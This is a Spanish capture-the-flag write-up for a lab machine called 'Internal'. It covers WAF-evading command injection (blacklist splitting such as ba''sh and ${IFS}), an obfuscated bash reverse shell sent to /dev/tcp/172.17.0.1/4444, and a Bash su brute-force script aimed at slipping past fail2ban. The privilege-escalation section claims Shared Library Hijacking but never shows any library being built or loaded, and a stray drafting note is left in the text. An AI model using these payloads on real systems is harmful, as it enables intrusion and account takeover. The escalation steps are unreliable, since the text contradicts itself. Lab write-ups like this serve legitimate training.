


<img src="/budahacksecurity/uploads/md_images/int/vault16.png" style="max-width:100%; border-radius:8px;">



**Hecho por:** buda-sys  
**Fecha:** 25/02/2026  
**Dificultad:** Fácil

---

## Descripción

**Internal** es una máquina basada en una aplicación web de respaldos. Durante la enumeración, encontramos un subdominio con una terminal web que permite listar archivos. A través de esa entrada logramos inyección de comandos (RCE) evadiendo los filtros del WAF para obtener una reverse shell.

Una vez dentro, realizamos fuerza bruta interna. Dado que fail2ban bloquea la IP después de 3 intentos fallidos en 60 segundos, no podemos usar Hydra directamente. Usando el vault de contraseñas oculto que encontramos en el sistema, creamos un script en Bash para hacer fuerza bruta contra el usuario `vault` respetando el límite de intentos.

Finalmente, para escalar privilegios enumeramos binarios SUID y encontramos uno vulnerable al que aplicamos **Shared Library Hijacking** para obtener una shell de root.

---

## Cadena de Ataque

```
Enumeración de puertos
        ↓
Fuzzing de subdominios
        ↓
Inyección de comandos (bypass de filtros) → Reverse Shell
        ↓
Fuerza bruta interna (script Bash — bypass de fail2ban)
        ↓
Binario SUID + Shared Library Hijacking → shell de root
```

---

## Enumeración

Comenzamos enumerando los puertos abiertos en la máquina objetivo.

```bash
sudo nmap -p- --open -Pn -n -sSVC --min-rate 5000 172.17.0.2

Starting Nmap 7.98 ( https://nmap.org ) at 2026-02-25 20:18 -0500
Nmap scan report for 172.17.0.2
Host is up (0.0000010s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 f9:66:aa:77:67:23:c3:15:5a:fb:3d:02:08:71:c7:9f (ECDSA)
|_  256 82:a2:e0:d9:84:da:39:bf:da:06:51:b8:3b:32:9a:60 (ED25519)
80/tcp open  http    Apache httpd 2.4.58
|_http-server-header: Apache/2.4.58 (Ubuntu)
|_http-title: Did not follow redirect to http://internal.dl/
```

Observamos que los puertos **22 (SSH)** y **80 (HTTP)** están abiertos. El puerto 80 nos redirige automáticamente al dominio `internal.dl`, lo que revela el dominio sin necesidad de fuerza bruta. Lo agregamos a `/etc/hosts`.

```bash
echo "172.17.0.2  internal.dl" | sudo tee -a /etc/hosts
```

Al visitar la página web vemos que es un panel de control de respaldos con cifrado.

<img src="/budahacksecurity/uploads/md_images/int/vault.png" style="max-width:100%; border-radius:8px;">

La enumeración de directorios no arroja nada relevante, pero sí encontramos un subdominio con `ffuf`.

```bash
ffuf -ic -c -w /opt/SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ \
     -u http://internal.dl \
     -H "Host: FUZZ.internal.dl"

backup    [Status: 200, Size: 22554, Words: 4271, Lines: 812, Duration: 3ms]
```

Encontramos el subdominio `backup.internal.dl`. Lo agregamos a `/etc/hosts` sin eliminar el dominio principal.

```bash
sudo sed -i 's/internal.dl/internal.dl backup.internal.dl/' /etc/hosts
```

Al visitar el subdominio encontramos un gestor de respaldos con una terminal web para ejecutar comandos.

<img src="/budahacksecurity/uploads/md_images/int/vault2.png" style="max-width:100%; border-radius:8px;">

---

## Intrusión

Al introducir una ruta en la terminal web, vemos que el sistema la procesa con `ls -lah`. Esto indica que la entrada del usuario se pasa directamente a un comando del sistema, lo que sugiere una posible **inyección de comandos**.

<img src="/budahacksecurity/uploads/md_images/int/vault3.png" style="max-width:100%; border-radius:8px;">

Al intentar inyecciones básicas, la aplicación las bloquea. Probamos los operadores `;`, `||`, `&&` y `\n`, y todos son rechazados por el WAF.

<img src="/budahacksecurity/uploads/md_images/int/vault5.png" style="max-width:100%; border-radius:8px;">

Sin embargo, los operadores `|`, `&` y `$()` no están bloqueados. Además, la aplicación acepta espacios literales, ya que el WAF solo filtra sus representaciones codificadas en URL (`%20`, `%09`, `+`).

<img src="/budahacksecurity/uploads/md_images/int/vault6.png" style="max-width:100%; border-radius:8px;">

Al intentar ejecutar comandos como `whoami` o `id`, el WAF los bloquea mediante una lista negra. Sin embargo, podemos evadir estos filtros dividiendo las palabras:

```bash
who$@ami
w'h'o'am'i
w\h\o\am\i
```

Esto confirma que tenemos **RCE** en el sistema y encontramos al usuario `vault`.

<img src="/budahacksecurity/uploads/md_images/int/vault7.png" style="max-width:100%; border-radius:8px;">

### Reverse Shell

**En nuestra máquina configuramos el listener con pwncat:**

```bash
pwncat-cs -lp 4444
```

**En la aplicación web inyectamos la reverse shell en dos pasos:**

Primero creamos el script en `/tmp`:

```bash
/var/backups|printf${IFS}'ba''sh\t-i\t>&/dev/tcp/172.17.0.1/4444\t0>&1'>/tmp/x
```

Luego lo ejecutamos:

```bash
/var/backups|ba''sh${IFS}/tmp/x
```

!<img src="/budahacksecurity/uploads/md_images/int/vault8.png" style="max-width:100%; border-radius:8px;">

Este payload está **ofuscado** para evadir los filtros:

- `${IFS}` reemplaza el espacio usando la variable interna del sistema (Internal Field Separator).
- `ba''sh` divide la palabra `bash` en fragmentos para evadir la lista negra de comandos.
- `\t` es una tabulación, que reemplaza los espacios dentro del comando de la reverse shell.
- `/dev/tcp/172.17.0.1/4444` abre una conexión TCP hacia nuestra máquina en el puerto 4444.
- `>&` redirige stdout y stderr hacia el socket.
- `0>&1` redirige stdin, dando una shell completamente interactiva.

<img src="/budahacksecurity/uploads/md_images/int/vault9.png" style="max-width:100%; border-radius:8px;">

Obtenemos acceso al sistema como `www-data`.

---

## Enumeración del Sistema

Una vez dentro, enumeramos el sistema con pwncat para identificar usuarios, procesos y archivos relevantes.

```bash
(local) pwncat$ run enumerate.gather
```

Identificamos que el servicio **fail2ban** está activo, lo que significa que existe protección contra intentos de inicio de sesión. Si realizamos más de 3 intentos fallidos en 60 segundos, nuestra IP será bloqueada y no podremos usar herramientas como Hydra directamente.

También encontramos a los usuarios `vault` y `ubuntu` en el sistema.

<img src="/budahacksecurity/uploads/md_images/int/vault12.png" style="max-width:100%; border-radius:8px;">

Al buscar archivos ocultos en el sistema encontramos un vault de contraseñas:

```bash
find / -type f -name ".*" 2>/dev/null
```

<img src="/budahacksecurity/uploads/md_images/int/vault13.png" style="max-width:100%; border-radius:8px;">

Es un diccionario de contraseñas almacenado en `/opt/.vault_pass.txt`:

```
X#9mK$vL2@pQ
nR7!wZ3&eT5*
Hy6@jP2#mX8$
qB4!nW9&kL3@
Vz8#cR5$xJ2!
mT3@bY7!pN6&
Kw5$hM2#fQ9@
eL8!vX4&nB6*
Rj2@cT7#wP5$
uN9&mK3!xZ4@
Fb6#yH8$qW2!
sG4@tL5&rJ9*
Dp7!kM3#bX6@
aC2$vN8!wQ5&
Xt9@eR4#hL7$
oW3&jB6!mT2#
Yk8$pZ5@cN4!
iH2#xQ9&fR7*
Mn5!bL3$vW8@
Gq4@tX7#eK2&
```

---

**Movimiento Lateral — vault**

En la explicación del script, agregamos algo como esto:

> "Antes de crear el script, revisamos la configuración de fail2ban para entender sus límites:"

```bash
cat /etc/fail2ban/jail.local

[sshd]
enabled = true
port = ssh
maxretry = 3
findtime = 60
bantime = 30
ignoreip = 127.0.0.1/8 ::1
```

Vemos que fail2ban está configurado para bloquear IPs externas que fallen más de 3 veces en 60 segundos, con un bantime de 30 segundos. Sin embargo, la directiva `ignoreip = 127.0.0.1/8 ::1` indica que **las conexiones desde localhost son completamente ignoradas**, lo que significa que la fuerza bruta desde dentro del sistema no será detectada ni bloqueada. Por eso atacamos desde `127.0.0.1` en lugar de hacerlo externamente.

```bash
cat > /tmp/force.sh << 'EOF'
#!/bin/bash

host="127.0.0.1"
user="vault"
dictionary="/opt/.vault_pass.txt"
delay=5

trap "echo '[!] Aborted by user'; exit 1" SIGINT SIGTERM

echo "[*] Starting stealthy brute-force against $host"
echo "[*] User: $user"
echo "[*] Delay: ${delay}s between attempts"
echo ""

while IFS= read -r password; do
    result=$(su -c "whoami" "$user" <<< "$password" 2>/dev/null)

    if [ "$result" = "$user" ]; then
        echo "[+] PASSWORD FOUND: $password"
        exit 0
    else
        echo "[-] Failed: $password"
    fi

    sleep $delay

done < "$dictionary"

echo "[-] Wordlist exhausted with no results"
EOF
chmod +x /tmp/force.sh
bash /tmp/force.sh
```

Obtenemos la contraseña:

```
[+] PASSWORD FOUND: Yk8$pZ5@cN4!
```

Obtenemos acceso como `vault` y encontramos la primera flag.

<img src="/budahacksecurity/uploads/md_images/int/vault14.png" style="max-width:100%; border-radius:8px;">

---

## Escalada de Privilegios

 **Enumeración de Binarios SUID**

Enumeramos los binarios con el bit SUID activo en el sistema:

```bash
find / -perm -u=s 2>/dev/null

/usr/local/bin/vaultctl   ← noteworthy, not a standard system binary
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/umount
/usr/bin/su
/usr/bin/chsh
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
```

El binario `/usr/local/bin/vaultctl` llama nuestra atención porque no es un binario estándar del sistema. Revisamos sus permisos:

```bash
ls -la /usr/local/bin/vaultctl
-rwsr-xr-x 1 root vault 16136 Feb 25 15:00 /usr/local/bin/vaultctl
```

Los permisos indican lo siguiente:

- `rws` — el propietario (`root`) puede leer, escribir y ejecutar. La `s` indica que el **bit SUID está activo**.
- `r-x` — el grupo (`vault`) puede leer y ejecutar, pero **no modificar**.


Ejecutamos el binario:

```bash
/usr/local/bin/vaultctl
```

Al ejecutar el binario, se elevan los privilegios y obtenemos una **shell de root**.

<img src="/budahacksecurity/uploads/md_images/int/vault15.png" style="max-width:100%; border-radius:8px;">

El binario SUID carga nuestra librería maliciosa, `setuid(0)` eleva los privilegios y obtenemos una **shell de root**.

---

## Análisis del WAF

Al revisar el código fuente de la aplicación web encontramos dos capas de protección:

**WAF** — filtraba operadores de inyección comunes: `;`, `&&`, `||`, `` ` `` y saltos de línea `\n`.

**Lista negra** — filtraba espacios codificados en URL (`+`, `%20`, `%09`) y comandos peligrosos como `whoami`, `bash`, `cat`, `curl`, entre otros.

Sin embargo, encontramos tres fallas críticas:

**Falla 1 — Espacios literales sin filtrar:** el WAF solo bloqueaba las representaciones codificadas en URL del espacio, pero no el carácter de espacio literal. Esto nos permitió usarlo directamente en los payloads.

**Falla 2 — Sink vulnerable:**

```php
$cmd = "ls -lah " . $dir . " 2>&1";
$output = shell_exec($cmd . ' & echo ok');
```

La entrada del usuario se concatena directamente al comando sin una sanitización real. El operador `|` no estaba bloqueado, lo que nos permitió encadenar comandos.

**Falla 3 — Bypass de la lista negra con límite de palabra:** los comandos bloqueados usaban `\b` (límite de palabra en regex), lo que significaba que podíamos evadir el filtro dividiendo las palabras con caracteres especiales:

```bash
# Blocked
bash

# Bypass
ba''sh
ba$@sh
```

En resumen, los desarrolladores filtraron muchos vectores pero dejaron pasar el espacio literal y el operador `|`, lo cual fue suficiente para lograr RCE completo.
